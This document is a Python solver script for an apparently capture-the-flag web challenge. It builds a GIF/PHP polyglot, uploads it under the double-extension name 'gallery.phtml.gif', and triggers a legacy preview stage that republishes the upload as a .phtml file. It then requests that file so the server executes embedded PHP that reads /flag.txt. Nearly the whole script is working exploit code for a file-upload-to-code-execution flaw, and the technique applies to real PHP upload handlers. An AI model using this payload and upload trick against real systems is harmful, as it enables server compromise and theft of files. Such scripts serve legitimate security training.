#!/usr/bin/env python3
"""Upload a valid image polyglot, then invoke the distinct legacy preview publication stage."""
import argparse
import base64
import re
import secrets
from urllib.parse import urlencode
from urllib.request import Request, urlopen

FLAG_RE = re.compile(r'DataCity\{[0-9A-Za-z_]+\}')
VALID_GIF = base64.b64decode('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7')


def request(base, path, data=None, content_type=None):
    headers = {'Content-Type': content_type} if content_type else {}
    with urlopen(Request(base + path, data=data, headers=headers), timeout=15) as response:
        return response.read()


def solve(base):
    boundary = '----' + secrets.token_hex(12)
    filename = 'gallery.phtml.gif'
    payload = VALID_GIF + b'\n<?php echo file_get_contents("/flag.txt"); ?>'
    body = (f'--{boundary}\r\nContent-Disposition: form-data; name="photo"; filename="{filename}"\r\nContent-Type: image/gif\r\n\r\n').encode() + payload + f'\r\n--{boundary}--\r\n'.encode()
    uploaded = request(base, '/', body, 'multipart/form-data; boundary=' + boundary).decode('utf-8', 'replace')
    ids = re.findall(r'name="id" value="([0-9a-f]{16})"', uploaded)
    if not ids:
        raise RuntimeError('Valid image upload was not accepted')
    prepared = request(base, '/preview.php', urlencode({'id': ids[0]}).encode()).decode('utf-8', 'replace')
    links = re.findall(r'href="(/uploads/[0-9a-f]{16}_preview\.phtml)"', prepared)
    if not links:
        raise RuntimeError('The separate preview stage did not publish the legacy derivative')
    result = request(base, links[0]).decode('utf-8', 'replace')
    match = FLAG_RE.search(result)
    if not match:
        raise RuntimeError('The published derivative was not interpreted as PHP')
    return match.group(0)


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('base_url')
    print(solve(parser.parse_args().base_url.rstrip('/')))
